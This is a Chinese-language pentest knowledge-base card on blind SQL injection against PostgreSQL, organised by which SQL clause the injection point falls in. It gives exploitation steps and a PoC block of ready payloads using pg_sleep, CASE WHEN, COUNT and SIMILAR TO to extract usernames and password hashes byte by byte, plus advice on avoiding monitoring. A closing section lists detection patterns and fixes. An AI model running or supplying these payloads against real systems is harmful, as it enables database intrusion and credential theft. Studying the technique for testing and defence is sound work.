---
id: web-generic-sqli-postgresql-clause-blind-extraction
title: PostgreSQL 按注入子句定制布尔/时间盲注：SELECT/WHERE/FROM/ORDER BY/OFFSET/HAVING 的 CASE WHEN+COUNT+SIMILAR TO+pg_sleep 构造
type: scenario
domain: web
path: web/generic/sqli
technique: postgresql-clause-adaptive-blind-extraction
tags:
- sqli
- postgresql
- blind
- time-based
- boolean-based
- clause
- pg-sleep
- similar-to
- case-when
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V963
  verified_at: '2026-11-18T08:13:59+08:00'
  notes: '已对照原文全文与唯一图(01: password=''''||(select password) 回显)核对：SELECT/WHERE/FROM/ORDER BY/OFFSET/HAVING 的 CASE WHEN+COUNT+SIMILAR TO+pg_sleep 构造、快速探测 payload、派生表别名 ss、::varchar/::integer、OFFSET 行数差均与原文一致；原文仅在 PostgreSQL 12.2 测试，属环境版本，affected_versions 留空正确；与 mysql-clause-position-injection-matrix、blind-filter-bypass-functions、time-blind-if-sleep-intruder 均为 related 非同链（数据库与表达式不同）。未在本机复现。'
url: /docs/web/generic/sqli/web-generic-sqli-postgresql-clause-blind-extraction/
draft: false
kb_aliases:
- PostgreSQL 子句盲注
- pg_sleep 时间盲注
- SIMILAR TO 前缀布尔
- CASE WHEN COUNT 盲注
- FROM 子句派生表注入
- ORDER BY 子句时间盲注
- OFFSET 行数泄露
- HAVING 注入
---

# 一句话结论

在 PostgreSQL 注入且不能堆叠查询时，先判断注入点落在 SELECT/WHERE/FROM/ORDER BY/OFFSET/HAVING 哪个子句，再按该子句的语法把「某表某列是否以指定字节前缀开头」包装成布尔或时间通道：字符串位置用 `''||(…)` 拼接、数值位置用 `|` 位或或 `+`，核心判断用 `(SELECT COUNT((SELECT 列 FROM 表 WHERE 列 SIMILAR TO '前缀%')))<>0`，配合 `CASE WHEN … THEN pg_sleep(20) ELSE '' END` 睡眠 20 秒，即可逐字节提取任意表数据；每个子句还可用一条 `pg_sleep(20)` 快速探测 payload 验证注入。

# 原理

- **子句决定 payload 形态**：注入点合法语法的上下文不同，能把表达式放进去的位置也不同。字符串值处用 `''||expr` 闭合再拼接，数值/表达式处用 `|`（按位或）或 `+` 让原值不影响结果，FROM 子句需要派生表并加别名 `ss`，ORDER BY 需要表达式保持布尔/可排序类型。
- **布尔判断构造**：`SELECT username FROM staff WHERE username SIMILAR TO 'M%'` 判断是否存在以 M 开头的用户名；`COUNT(...)<>0` 把结果变成布尔；`CASE WHEN (…)<>0 THEN <true 分支> ELSE <false 分支> END` 再把布尔映射到不同返回值或不同时延。
- **时间通道**：把 true 分支换成 `pg_sleep(20)`，false 分支换成 `''` 或 `1`，响应是否延迟约 20 秒即对应条件真假；适合没有回显的接口。`SELECT pg_sleep(20)` 可直接作为快速探测。
- **回显/布尔通道**：WHERE 子句里让拼接结果决定返回哪组行——例如 `first_name = ''||(SELECT CASE WHEN (…)<>0 THEN 'Penelope' ELSE '' END)`，条件为真时返回 Penelope 的行，为假时返回空集（原文图：用 `password=''||(select password)` 直接带出密码列）。
- **逐字节暴力**：把 `SIMILAR TO '前缀%'` 的前缀逐字符扩展（可先用 `LENGTH()` 求长度），每轮枚举一个字节，直到条件不再成立，从而还原完整字符串；字母表就是 `SIMILAR TO` 模式里的字符集。
- **各子句要点**：
  - SELECT/UNION：`UNION SELECT` 把数据追加到输出；`||` 把列拼到同一行；`'||pg_sleep(...)` 做时间盲注。
  - WHERE：`''||(SELECT …)` 闭合原字符串并拼接；无回显时把 CASE 分支换成 pg_sleep。
  - FROM：注入派生表 `(SELECT * FROM [表] WHERE [列]=值|(表达式)) ss; -- -`，必须提供合法表名/列名与任意非保留字别名；字符串列用 `'asd'::varchar||(表达式)`。
  - ORDER BY：用多层嵌套 `SELECT CASE WHEN COUNT((SELECT (SELECT CASE WHEN COUNT((SELECT username FROM staff WHERE username SIMILAR TO 'M%'))<>0 THEN pg_sleep(20) ELSE '' END)))<>0 THEN true ELSE false END` 保持 ORDER BY 语法合法；ORDER BY 不改变输出顺序时必须以 pg_sleep 作为唯一信号。
  - OFFSET：`OFFSET 0|(SELECT LENGTH((SELECT …)))` 用返回行数的变化推断长度；`OFFSET 0+(SELECT LENGTH(…))` 用加法同理；数据量大、能数出被删行数时最直观。
  - HAVING：`' AND (SELECT COUNT((SELECT password FROM staff WHERE password SIMILAR TO '8%' LIMIT 1)))=1; -- -` 与 AND 组合；无回显时同样换 pg_sleep。
- **为什么可行**：PostgreSQL 允许在任意表达式位置嵌套子查询与 CASE，`SIMILAR TO` 提供了前缀匹配的布尔 oracle，`pg_sleep` 提供了可观测的时间 oracle；只要注入点能放入一个表达式，就能把任意数据查询映射成时延或行集差异。

# 触发条件

- 目标为 PostgreSQL（原文在 12.2 上验证），注入值可进入目标子句且未参数化。
- 不能/不使用堆叠查询；SELECT、UNION、WHERE、FROM、ORDER BY、OFFSET、HAVING 中至少一个子句可控。
- 需要已知（或能猜出）一个表名与列名用于判断子查询；WHERE/FROM 回显通道还需要原查询中存在可控的已知值。
- `pg_sleep` 未被禁用，或可用 `LENGTH`/行数差异等布尔通道替代；语句超时需长于睡眠时间。
- 可测量响应时间或返回行数/行集差异。

# 利用步骤

1. **判断子句**：用单引号/括号/运算符试探注入点上下文，确定落在哪个子句（SELECT 列、WHERE 条件、FROM 表、ORDER BY、OFFSET、HAVING）。
2. **快速探测**：按子句发对应 `pg_sleep(20)` payload（见 PoC），响应显著延迟即注入成立。
3. **确定数据源**：猜/枚举表名列名；先用 `LENGTH()` 求目标字符串长度。
4. **逐字节提取**：以 `SIMILAR TO '已知前缀%'` 为条件，用 CASE WHEN + COUNT + pg_sleep（或行集差异）判断下一个字符，循环扩展前缀。
5. **跨表读取**：子查询可指向任意表（如 `staff.password`），按同样方式读取用户名、密码哈希等。
6. **收尾**：还原出完整数据后停止高延迟请求，避免触发监控；记录请求与响应时间作为证据。

# PoC

```sql
-- 快速探测（子句不同则 payload 不同；整数位置）
pg_sleep(20); -- -
'||pg_sleep(20); -- -
(SELECT CASE WHEN COUNT((SELECT pg_sleep(20)))<>0 THEN true ELSE false END); -- -
(COUNT((SELECT pg_sleep(20)))=1); -- -
1|(SELECT COUNT((SELECT pg_sleep(20)))); -- -
1'::integer + 1|(SELECT COUNT((SELECT pg_sleep(20)))); -- -

-- 快速探测（FROM 子句，需合法表/列与别名）
(SELECT * FROM [TABLE] WHERE [COLUMN]=1|(SELECT (SELECT CASE WHEN COUNT((SELECT pg_sleep(20)))<>0 THEN 1 ELSE 2 END))) ss; -- -
(SELECT * FROM [TABLE] WHERE [COLUMN] = 'asd'::varchar||(SELECT (SELECT CASE WHEN COUNT((SELECT pg_sleep(20)))<>0 THEN 1 ELSE 2 END))) ss; -- -

-- WHERE 回显布尔：条件为真才返回 Penelope 的行
SELECT first_name FROM actor WHERE first_name = ''||(SELECT CASE WHEN (SELECT COUNT((SELECT username FROM staff WHERE username SIMILAR TO 'M%')))<>0 THEN 'Penelope' ELSE '' END);
-- 图例：select * from ctf where username = 'admin' and password=''||(select password); 直接把 password 列拼进条件

-- FROM 子句时间盲注（条件为真睡 20 秒）
SELECT address FROM (SELECT * FROM address WHERE address=''||(SELECT CASE WHEN (SELECT COUNT((SELECT username FROM staff WHERE username SIMILAR TO 'M%')))<>0 THEN pg_sleep(20) ELSE '' END)) ss; -- -

-- ORDER BY 子句时间/布尔（必须由 pg_sleep 触发信号）
SELECT address FROM address ORDER BY (
    SELECT CASE WHEN COUNT((
        SELECT (
            SELECT CASE WHEN COUNT((
                SELECT username FROM staff WHERE username SIMILAR TO 'M%'))
            <>0 THEN pg_sleep(20) ELSE '' END)
        ))
    <>0 THEN true ELSE false END); -- -

-- OFFSET 行数泄露：被删掉的行数 = 目标字符串长度
SELECT address FROM address OFFSET 0|(SELECT LENGTH((SELECT username FROM staff WHERE username SIMILAR TO 'M%')));
SELECT address FROM address OFFSET 0+(SELECT LENGTH((SELECT password FROM staff WHERE password SIMILAR TO '8%' LIMIT 1)));

-- HAVING 布尔/时间
t' AND (SELECT COUNT((SELECT password FROM staff WHERE password SIMILAR TO '8%' LIMIT 1))) = 1; -- -
```

# 变体与关联

- 同族子句矩阵：[[web-generic-sqli-mysql-clause-position-injection-matrix]]（MySQL 的 SELECT/INSERT/UPDATE/DELETE 子句定位与 error/time/bool/UNION/堆叠 PoC）；本卡是 PostgreSQL 专属表达式（`SIMILAR TO`、`pg_sleep`、`||`、`::type`、派生表别名）。
- 时间盲注通用手法：[[web-generic-sqli-time-blind-if-sleep-intruder]]、[[web-generic-sqli-filepress-order-orderby-time-blind]]（ORDER BY 时间盲注实战）。
- 堆叠可用时的更强利用：[[web-generic-sqli-postgresql-syntax-waf-bypass]]（同篇的绕过与堆叠部分）、[[web-generic-sqli-postgres-copy-to-program-rce]]。
- 变体：`SIMILAR TO` 可换 `LIKE`/`substr`/`left` 前缀判断；`pg_sleep` 可换 `LENGTH()` 行数差异、报错、或大量数据导致的行集变化；`COUNT(...)<>0` 可换 `EXISTS(...)`；逐字节可用 ASCII/比较运算替代前缀模式。
- 边界：`pg_sleep` 被禁用、语句超时短于睡眠时间、驱动不支持多结果集、只读且无已知表列时，对应通道失效；原文仅在 PostgreSQL 12.2 验证，其他版本/分支（GaussDB 等）语法可能有差异。

# 检测与防御

- 检测：请求参数中出现 `pg_sleep(`、`SIMILAR TO`、`CASE WHEN COUNT((SELECT`、`::varchar`/`::integer`、`OFFSET 0|(`/`OFFSET 0+(`、派生表别名 ` ss` 等组合；同一参数短时间重复请求且响应时间呈 20 秒级规律。
- 修复：参数化查询/预编译，禁止拼接；对排序字段、列名、表名做白名单映射。
- 加固：数据库设置 `statement_timeout` 限制睡眠型盲注窗口；账号最小权限；监控慢查询与含 `pg_sleep`/`SIMILAR TO` 的 SQL；WAF 对 SQL 语义做归一化后检测嵌套子查询与时间函数。
